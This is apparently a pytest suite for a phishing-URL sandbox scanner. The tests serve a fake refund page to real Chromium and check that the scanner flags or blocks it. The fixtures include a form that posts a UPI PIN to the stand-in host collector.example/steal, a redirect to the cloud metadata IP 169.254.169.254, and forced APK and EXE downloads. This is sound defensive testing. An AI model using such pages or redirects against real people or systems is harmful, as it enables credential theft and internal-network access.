"""Live sandbox test: real Chromium against a throw-away local web server.

The server is on 127.0.0.1, which the sandbox (rightly) treats as internal. For THIS test only, the worker's
resolver is patched to pretend 127.0.0.1 is public, so we can observe the browser logic (redirect hops,
download blocking, form inspection). Redirects to 169.254.169.254 still go through the REAL guard.
Skipped automatically when Playwright/Chromium is not installed.
"""
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from app import netguard, sandbox_worker as worker

pytestmark = pytest.mark.live_browser

PAGES = {
    "/": (200, {"Content-Type": "text/html"}, b"""<html><head><title>Refund Portal</title></head><body>
        <h1>Claim your refund</h1><p>Enter your UPI PIN to receive the money</p>
        <form action="http://collector.example/steal" method="post"><input type="password" name="pin"></form>
        </body></html>"""),
    "/redir": (302, {"Location": "http://169.254.169.254/latest/meta-data/"}, b""),
    "/dl": (200, {"Content-Type": "application/vnd.android.package-archive",
                  "Content-Disposition": 'attachment; filename="kyc_update.apk"'}, b"PK\x03\x04fake"),
    "/js": (200, {"Content-Type": "text/html"},
            b"<html><head><title>Loading</title></head><body><script>setTimeout(function(){location.href='/get.exe'},100)</script></body></html>"),
}


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        status, headers, body = PAGES.get(self.path.split("?")[0], (404, {"Content-Type": "text/plain"}, b"nf"))
        self.send_response(status)
        for k, v in headers.items():
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


@pytest.fixture(scope="module")
def base_url():
    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_address[1]}"
    server.shutdown()


@pytest.fixture
def pretend_loopback_is_public(monkeypatch):
    real_assert, real_public = netguard.assert_public_host, netguard.is_public_ip
    monkeypatch.setattr(worker, "assert_public_host",
                        lambda host, port: ["93.184.216.34"] if host == "127.0.0.1" else real_assert(host, port))
    monkeypatch.setattr(worker, "is_public_ip", lambda ip: True if ip == "127.0.0.1" else real_public(ip))


def scan(url):
    report = worker.run(url)
    if report["status"] == "unavailable":
        pytest.skip(report["error"])
    return report


def test_real_internal_target_is_blocked_before_browser_starts(base_url):
    report = worker.run(base_url + "/")  # no patching: 127.0.0.1 is internal
    assert report["status"] == "blocked"
    assert report["blocked_requests"][0]["reason"] == "internal_address"
    assert report["requests_made"] == 0 and report["chromium_sandbox"] is None


def test_page_inspection(base_url, pretend_loopback_is_public):
    r = scan(base_url + "/")
    assert r["status"] == "completed", r
    assert r["page_title"] == "Refund Portal"
    assert r["has_password_field"] is True
    assert any("collector.example" in a for a in r["form_actions"])
    assert "UPI PIN" in r["text_excerpt"]
    assert r["chromium_sandbox"] in (True, False)


def test_redirect_hop_to_metadata_ip_is_blocked(base_url, pretend_loopback_is_public):
    r = scan(base_url + "/redir")
    assert r["status"] == "blocked", r
    assert any(b["reason"] == "internal_address" and "169.254.169.254" in b["url"] for b in r["blocked_requests"])


def test_forced_download_is_flagged_and_not_saved(base_url, pretend_loopback_is_public):
    r = scan(base_url + "/dl")
    assert r["downloads"], r
    assert any("apk" in d["reason"].lower() or "download" in d["reason"].lower() or "installable" in d["reason"].lower()
               for d in r["downloads"])


def test_javascript_redirect_to_exe_is_blocked(base_url, pretend_loopback_is_public):
    r = scan(base_url + "/js")
    assert any(b["reason"] == "risky_download" and b["url"].endswith("/get.exe") for b in r["blocked_requests"]), r
    assert r["downloads"]


def test_direct_apk_link_never_starts_browser():
    r = worker.run("https://example.com/kyc/update.apk")
    assert r["status"] == "blocked" and r["blocked_requests"][0]["reason"] == "risky_download"
